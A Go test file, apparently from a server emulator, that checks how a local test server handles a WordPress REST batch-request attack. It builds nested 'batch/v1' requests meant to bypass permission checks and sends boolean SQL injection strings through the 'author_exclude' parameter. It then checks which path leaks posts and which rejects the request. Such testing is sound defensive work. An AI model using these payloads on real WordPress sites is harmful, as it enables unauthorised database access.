package xenon

import (
	"io"
	"net/http"
	"net/url"
	"strings"
	"testing"
)

func TestWP2Shell(t *testing.T) {
	srv := newServer(t)
	batch := func(prefix, authorExclude string) string {
		p := "/wp/v2/posts/999"
		if authorExclude != "" {
			p += "?" + url.Values{"author_exclude": {authorExclude}}.Encode()
		}
		body := `{"requests":[{"method":"POST","path":"///"},{"method":"POST","path":"/wp/v2/posts","body":{"requests":[` +
			`{"method":"POST","path":"///"},{"method":"GET","path":"` + p + `"},{"method":"GET","path":"/wp/v2/posts"}]}},` +
			`{"method":"POST","path":"/batch/v1","body":{"requests":[]}}]}`
		res, err := http.Post(srv.URL+prefix+"wp-json/batch/v1", "application/json", strings.NewReader(body))
		if err != nil {
			t.Fatal(err)
		}
		defer res.Body.Close()
		b, _ := io.ReadAll(res.Body)
		return string(b)
	}
	const listed = `"body":[{"id":12`
	if got := batch("/press/", ""); !strings.Contains(got, listed) {
		t.Errorf("misalignment: %s", got)
	}
	if got := batch("/press/", "0) AND (5=5) AND post_author NOT IN (0"); !strings.Contains(got, listed) {
		t.Errorf("true: %s", got)
	}
	if got := batch("/press/", "0) AND (5=6) AND post_author NOT IN (0"); !strings.Contains(got, `"body":[],`) {
		t.Errorf("false: %s", got)
	}
	if got := batch("/safe/press/", ""); strings.Contains(got, listed) || !strings.Contains(got, "rest_cannot_create") {
		t.Errorf("safe: %s", got)
	}
}
